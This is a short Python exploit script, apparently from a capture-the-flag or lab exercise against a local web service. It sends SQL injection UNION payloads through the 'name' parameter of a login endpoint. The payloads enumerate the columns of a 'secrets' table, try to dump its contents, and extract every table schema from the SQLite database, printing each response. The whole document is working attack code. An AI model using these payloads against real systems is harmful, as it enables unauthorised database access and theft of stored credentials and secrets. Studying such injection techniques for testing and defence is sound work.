import urllib.request
from urllib.parse import quote

base = "http://127.0.0.1:26785"

# Extract from secrets table
queries = [
    ("test", "' UNION SELECT (SELECT group_concat(name) FROM pragma_table_info('secrets'))--", "secrets-cols"),
    ("test", "' UNION SELECT (SELECT group_concat(concat(col1,':',col2)) FROM (SELECT * FROM secrets))--", "secrets-try"),
    ("test", "' UNION SELECT sql FROM sqlite_master WHERE name='secrets'--", "secrets-schema"),
    ("test", "' UNION SELECT (SELECT group_concat(sql, '|||') FROM sqlite_master)--", "all-schemas"),
]

for u, n, desc in queries:
    url = f"{base}/api/login?user={quote(u)}&name={quote(n)}"
    try:
        req = urllib.request.urlopen(url, timeout=5)
        body = req.read().decode()
        print(f"[{desc:30s}] body={body!r}")
    except Exception as e:
        print(f"[{desc:30s}] ERROR: {e}")

